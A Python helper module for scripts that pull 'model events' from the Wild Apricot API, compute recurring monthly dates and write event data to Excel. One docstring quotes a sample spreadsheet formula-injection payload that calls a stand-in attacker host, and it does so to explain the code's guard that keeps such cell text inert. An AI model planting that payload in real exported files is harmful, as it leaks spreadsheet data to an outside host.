"""Shared helpers for the Wild Apricot event scripts.

Used by getWildApricotEvents.py (command line) and getWildApricotEventsWeb.py (web).
The Wild Apricot API key comes from Azure Key Vault when KEY_VAULT_URL is set (as it is
on Azure), otherwise from WA_API_KEY in the environment or a .env file.
"""
import base64
import copy
import os
from datetime import date, datetime, timedelta
from zoneinfo import ZoneInfo, ZoneInfoNotFoundError

import requests
from dateutil.rrule import FR, MO, MONTHLY, SA, SU, TH, TU, WE, rrule
from dotenv import load_dotenv
from openpyxl import Workbook

load_dotenv()

DEFAULT_SECRET_NAME = "wa-api-key"
_api_key_cache = {}


def get_api_key():
    """The Wild Apricot API key.

    With KEY_VAULT_URL set, the key is read once from that Key Vault (secret named by
    WA_API_KEY_SECRET_NAME, default "wa-api-key") using the app's managed identity, or
    your Azure CLI sign-in when run elsewhere. Otherwise it is WA_API_KEY from the
    environment or .env. Raises RuntimeError when there is no key.
    """
    if "key" in _api_key_cache:
        return _api_key_cache["key"]
    vault_url = os.environ.get("KEY_VAULT_URL", "").strip()
    if vault_url:
        try:  # only needed on Azure, so imported only then
            from azure.identity import DefaultAzureCredential
            from azure.keyvault.secrets import SecretClient
        except ImportError as exc:
            raise RuntimeError(
                "KEY_VAULT_URL is set but azure-identity and azure-keyvault-secrets are not installed"
            ) from exc
        name = os.environ.get("WA_API_KEY_SECRET_NAME", "").strip() or DEFAULT_SECRET_NAME
        try:
            key = SecretClient(vault_url, DefaultAzureCredential()).get_secret(name).value
        except Exception as exc:
            raise RuntimeError(f"Could not read secret {name!r} from Key Vault {vault_url}: {exc}") from exc
        if not key:
            raise RuntimeError(f"Secret {name!r} in Key Vault {vault_url} is empty")
    else:
        key = os.environ.get("WA_API_KEY", "").strip()
        if not key:
            raise RuntimeError("Set WA_API_KEY in .env, or KEY_VAULT_URL to read it from Key Vault")
    _api_key_cache["key"] = key
    return key


AUTH_URL = "https://oauth.wildapricot.org/auth/token"
API_BASE = "https://api.wildapricot.org/v2.2"
PAGE_SIZE = 100
MODEL_PREFIX = "(Model Event)"
DATE_FORMAT = "%m-%d-%Y"
WEEKDAY_NAMES = ["monday", "tuesday", "wednesday", "thursday", "friday", "saturday", "sunday"]
WEEKDAYS = [MO, TU, WE, TH, FR, SA, SU]  # same order as WEEKDAY_NAMES
DEFAULT_WEEKDAY = 1  # index into WEEKDAY_NAMES (tuesday), when the user doesn't say
DEFAULT_WEEK = 1  # which occurrence of the weekday in the month, when the user doesn't say
DEFAULT_OCCURRENCES = 1  # how many dates to list, when the user doesn't say
MAX_OCCURRENCES = 24


def get_token(api_key):
    creds = base64.b64encode(f"APIKEY:{api_key}".encode()).decode()
    resp = requests.post(
        AUTH_URL,
        headers={"Authorization": f"Basic {creds}"},
        data={"grant_type": "client_credentials", "scope": "auto"},
        timeout=30,
    )
    resp.raise_for_status()
    return resp.json()["access_token"]


def make_session(api_key):
    """Return a requests session authorized with an access token for `api_key`."""
    session = requests.Session()
    session.headers["Authorization"] = f"Bearer {get_token(api_key)}"
    session.headers["Accept"] = "application/json"
    return session


def get_account_id(session):
    resp = session.get(f"{API_BASE}/accounts", timeout=30)
    resp.raise_for_status()
    return resp.json()[0]["Id"]


def get_model_events(session, account_id):
    """Return events named "(Model Event) ...", newest first.

    The API only supports substring matching, so the filter is applied
    server-side with substringof and the prefix is confirmed here.
    """
    events, skip = [], 0
    while True:
        resp = session.get(
            f"{API_BASE}/accounts/{account_id}/events",
            params={
                "$filter": f"substringof(Name, '{MODEL_PREFIX}')",
                "$sort": "ByStartDate desc",
                "$skip": skip,
                "$top": PAGE_SIZE,
                "$async": "false",
            },
            timeout=60,
        )
        resp.raise_for_status()
        batch = resp.json().get("Events", [])
        events.extend(e for e in batch if e["Name"].startswith(MODEL_PREFIX))
        if len(batch) < PAGE_SIZE:
            return events
        skip += PAGE_SIZE


def display_name(name):
    """The event name without the "(Model Event)" prefix."""
    name = name or ""
    return name[len(MODEL_PREFIX):].strip() if name.startswith(MODEL_PREFIX) else name


def get_event(session, account_id, event_id):
    """Return the full event, including its details and registration types."""
    resp = session.get(f"{API_BASE}/accounts/{account_id}/events/{event_id}", timeout=30)
    resp.raise_for_status()
    return resp.json()


# Wild Apricot names its time zones the Windows way; these are the ones we can convert.
ZONE_IDS = {
    "Eastern Standard Time": "America/New_York",
    "Central Standard Time": "America/Chicago",
    "Mountain Standard Time": "America/Denver",
    "US Mountain Standard Time": "America/Phoenix",
    "Pacific Standard Time": "America/Los_Angeles",
    "Alaskan Standard Time": "America/Anchorage",
    "Hawaiian Standard Time": "Pacific/Honolulu",
}
# Fields Wild Apricot fills in itself, so they are left out of a new event.
READ_ONLY_EVENT_KEYS = (
    "Id", "Url", "PendingRegistrationsCount", "ConfirmedRegistrationsCount",
    "WaitListRegistrationCount", "CheckedInAttendeesNumber", "InviteeStat", "HasEnabledRegistrationTypes",
)
READ_ONLY_DETAILS_KEYS = ("TotalPaid", "TotalDue")
READ_ONLY_REGISTRATION_TYPE_KEYS = ("Id", "Url", "EventId", "CurrentRegistrantsCount", "WaitListRegistrationCount")


def parse_time(text):
    """Parse "HH:MM" (or "HH:MM:SS") into a time; blank means None."""
    text = (text or "").strip()
    if not text:
        return None
    for fmt in ("%H:%M", "%H:%M:%S"):
        try:
            return datetime.strptime(text, fmt).time()
        except ValueError:
            pass
    raise ValueError(f"invalid time {text!r}; use HH:MM")


def move_to_date(start_text, end_text, new_date, zone_name=None, start_time=None, end_time=None):
    """Return (StartDate, EndDate) texts moved to `new_date`.

    The model event's times of day are kept unless `start_time` / `end_time` are given.
    The event keeps its length in days (an end time earlier than the start time on a
    one-day event means the next day). The UTC offset follows the event's time zone on
    the new date (daylight saving), when the zone is known; otherwise the original
    offset is kept.
    """
    start = datetime.fromisoformat(start_text)
    end = datetime.fromisoformat(end_text) if end_text else None
    tz = start.tzinfo
    if zone_name in ZONE_IDS:
        try:
            tz = ZoneInfo(ZONE_IDS[zone_name])
        except ZoneInfoNotFoundError:
            pass
    new_start = datetime.combine(new_date, start_time or start.time())
    new_end = None
    if end:
        days = (end.date() - start.date()).days
        new_end = datetime.combine(new_date + timedelta(days=days), end_time or end.time())
        if end_time and new_end < new_start:  # e.g. 7pm to 1am
            new_end += timedelta(days=1)
    start_text = new_start.replace(tzinfo=tz).isoformat()
    return start_text, new_end.replace(tzinfo=tz).isoformat() if new_end else end_text


def new_event_body(model_event, new_date, start_time=None, end_time=None):
    """Return the JSON body to create a copy of `model_event` on `new_date`.

    `model_event` is the full event from get_event. The "(Model Event)" prefix is
    dropped from the name and fields Wild Apricot assigns itself are removed. The
    times of day come from `start_time` / `end_time` when given, else the model's.
    """
    body = copy.deepcopy(model_event)
    for key in READ_ONLY_EVENT_KEYS:
        body.pop(key, None)
    details = body.get("Details") or {}
    for key in READ_ONLY_DETAILS_KEYS:
        details.pop(key, None)
    for reg_type in details.get("RegistrationTypes") or []:
        for key in READ_ONLY_REGISTRATION_TYPE_KEYS:
            reg_type.pop(key, None)
    body["Name"] = display_name(body.get("Name", ""))
    # The "recurrence:<pattern>" tag only picks the pattern for the model event.
    if body.get("Tags"):
        body["Tags"] = [t for t in body["Tags"] if not str(t).strip().lower().startswith("recurrence:")]
    zone_name = (details.get("TimeZone") or {}).get("ZoneId")
    body["StartDate"], body["EndDate"] = move_to_date(
        model_event["StartDate"], model_event.get("EndDate"), new_date, zone_name, start_time, end_time
    )
    # A time the model didn't have (an all-day event) is now specified.
    if start_time and start_time != datetime.fromisoformat(model_event["StartDate"]).time():
        body["StartTimeSpecified"] = True
    if end_time and model_event.get("EndDate"):
        if end_time != datetime.fromisoformat(model_event["EndDate"]).time():
            body["EndTimeSpecified"] = True
    return body


def flatten(value, prefix=""):
    """Flatten nested JSON into {"Details.TimeZone.ZoneId": "...", "Tags": "a, b", ...}.

    Objects become dotted paths, lists of plain values are joined with ", ", and lists of
    objects get an index: "Details.RegistrationTypes[0].BasePrice".
    """
    flat = {}
    if isinstance(value, dict):
        for key, item in value.items():
            flat.update(flatten(item, f"{prefix}.{key}" if prefix else key))
    elif isinstance(value, list):
        if all(not isinstance(item, (dict, list)) for item in value):
            flat[prefix] = ", ".join(str(item) for item in value)
        else:
            for index, item in enumerate(value):
                flat.update(flatten(item, f"{prefix}[{index}]"))
    else:
        flat[prefix] = value
    return flat


FIRST_COLUMNS = ("Name", "StartDate", "EndDate", "Location")  # shown first in the event sheet
EXCEL_CELL_LIMIT = 32767  # most characters Excel keeps in one cell


def write_event_bodies_excel(bodies, path):
    """Write new-event bodies (see new_event_body) to Excel: one row per event, one column per field."""
    rows = [flatten(body) for body in bodies]
    columns = list(FIRST_COLUMNS)
    for row in rows:
        columns.extend(key for key in row if key not in columns)
    wb = Workbook()
    ws = wb.active
    ws.title = "New Events"
    _append_text_safe(ws, columns)
    for row in rows:
        _append_text_safe(ws, [_cell(row.get(column)) for column in columns])
    ws.freeze_panes = "B2"
    for index, column in enumerate(columns, start=1):
        longest = max([len(column)] + [len(str(_cell(row.get(column)) or "")) for row in rows])
        ws.column_dimensions[ws.cell(row=1, column=index).column_letter].width = min(longest + 2, 50)
    wb.save(path)


FORMULA_STARTS = ("=", "+", "-", "@", "\t", "\r")  # what spreadsheets may treat as a formula


def _append_text_safe(ws, values):
    """Append a row, keeping every piece of text as text.

    openpyxl stores a string starting with "=" as a live formula, so event text such as
    =HYPERLINK("https://evil.example/?"&A1) would run when the file is opened. Mark such
    cells as plain strings instead; the value itself is kept exactly.
    """
    ws.append(values)
    for cell in ws[ws.max_row]:
        if isinstance(cell.value, str) and cell.value.startswith(FORMULA_STARTS):
            cell.data_type = "s"
            cell.quotePrefix = True  # Excel shows it as text, and keeps it text when edited


def _cell(value):
    """An Excel-safe cell value: long text is cut to Excel's cell limit."""
    if isinstance(value, str) and len(value) > EXCEL_CELL_LIMIT:
        return value[: EXCEL_CELL_LIMIT - 1] + "…"
    return value


def first_tuesdays(occurrences=3, today=None):
    """Return the next `occurrences` first-Tuesdays-of-the-month, on or after the start date."""
    today = today or date.today()
    rule = rrule(MONTHLY, dtstart=today, byweekday=TU(1), count=occurrences)
    return [d.date() for d in rule]


def nth_xday(weekday=TU, n=1, occurrences=3, today=None):
    """Return the next `occurrences` nth-`weekday`-of-the-month dates, on or after the start date.

    `weekday` is a dateutil weekday constant (MO, TU, WE, TH, FR, SA, SU).
    """
    today = today or date.today()
    rule = rrule(MONTHLY, dtstart=today, byweekday=weekday(n), count=occurrences)
    return [d.date() for d in rule]


def nth_xday_multi(weekdays, n=1, occurrences=3, today=None):
    """Like nth_xday, but for 1 to 7 weekdays at once, returned in date order.

    `weekdays` is a list of dateutil weekday constants (MO, TU, ...). `n` is
    one occurrence (1 = first) or a list of them, e.g. [1, 3] for the first and
    third. Returns the next `occurrences` dates in total (not per weekday), on
    or after the start date.
    """
    weekdays = list(dict.fromkeys(weekdays))  # drop repeats, keep order
    if not 1 <= len(weekdays) <= 7:
        raise ValueError("weekdays must contain between 1 and 7 different weekdays")
    nths = list(dict.fromkeys([n] if isinstance(n, int) else n))
    if not nths:
        raise ValueError("n must contain at least one value")
    today = today or date.today()
    rule = rrule(
        MONTHLY,
        dtstart=today,
        byweekday=[weekday(k) for weekday in weekdays for k in nths],
        count=occurrences,
    )
    return [d.date() for d in rule]


def parse_start(text):
    """Parse a MM-DD-YYYY or MM/DD/YYYY start date; blank means today."""
    text = (text or "").strip()
    if not text:
        return date.today()
    return datetime.strptime(text.replace("/", "-"), DATE_FORMAT).date()


def format_dates(dates):
    return ", ".join(d.strftime(DATE_FORMAT) for d in dates)


def parse_weekday(text):
    """Parse a weekday name ("tuesday" or "tue") into an index; blank means DEFAULT_WEEKDAY."""
    text = (text or "").strip().lower()
    if not text:
        return DEFAULT_WEEKDAY
    for index, name in enumerate(WEEKDAY_NAMES):
        if len(text) >= 3 and name.startswith(text):
            return index
    raise ValueError(text)


def parse_week(text):
    """Parse which occurrence of the weekday in the month (1-4); blank means DEFAULT_WEEK."""
    text = (text or "").strip()
    if not text:
        return DEFAULT_WEEK
    week = int(text)
    if not 1 <= week <= 4:
        raise ValueError(week)
    return week


def parse_occurrences(text):
    """Parse how many dates to list (1-MAX_OCCURRENCES); blank means DEFAULT_OCCURRENCES."""
    text = (text or "").strip()
    if not text:
        return DEFAULT_OCCURRENCES
    occurrences = int(text)
    if not 1 <= occurrences <= MAX_OCCURRENCES:
        raise ValueError(occurrences)
    return occurrences


def recurring_dates(
    start=None, week=DEFAULT_WEEK, occurrences=DEFAULT_OCCURRENCES, weekday=DEFAULT_WEEKDAY
):
    """Recurring dates for display, e.g. "02-09-2027, 03-09-2027, 04-13-2027".

    `weekday` is an index into WEEKDAY_NAMES.
    """
    return format_dates(nth_xday(WEEKDAYS[weekday], n=week, occurrences=occurrences, today=start))


def write_excel(
    events,
    path,
    start=None,
    week=DEFAULT_WEEK,
    occurrences=DEFAULT_OCCURRENCES,
    weekday=DEFAULT_WEEKDAY,
    recurring=None,
    recurring_by_id=None,
):
    """Write events to Excel.

    `recurring` (a display string) overrides the week/occurrences/weekday dates for every
    event, and `recurring_by_id` ({event id: display string}) overrides it per event.
    """
    wb = Workbook()
    ws = wb.active
    ws.title = "Model Events"
    _append_text_safe(ws, ["Name", "End Date", "Url", "Recurring Dates"])
    recurring = recurring or recurring_dates(start, week, occurrences, weekday)
    recurring_by_id = recurring_by_id or {}
    for e in events:
        _append_text_safe(
            ws,
            [
                display_name(e.get("Name")),
                e.get("EndDate"),
                e.get("Url"),
                recurring_by_id.get(e.get("Id"), recurring),
            ]
        )
    ws.freeze_panes = "A2"
    for col, width in zip("ABCD", (50, 24, 50, 36)):
        ws.column_dimensions[col].width = width
    wb.save(path)
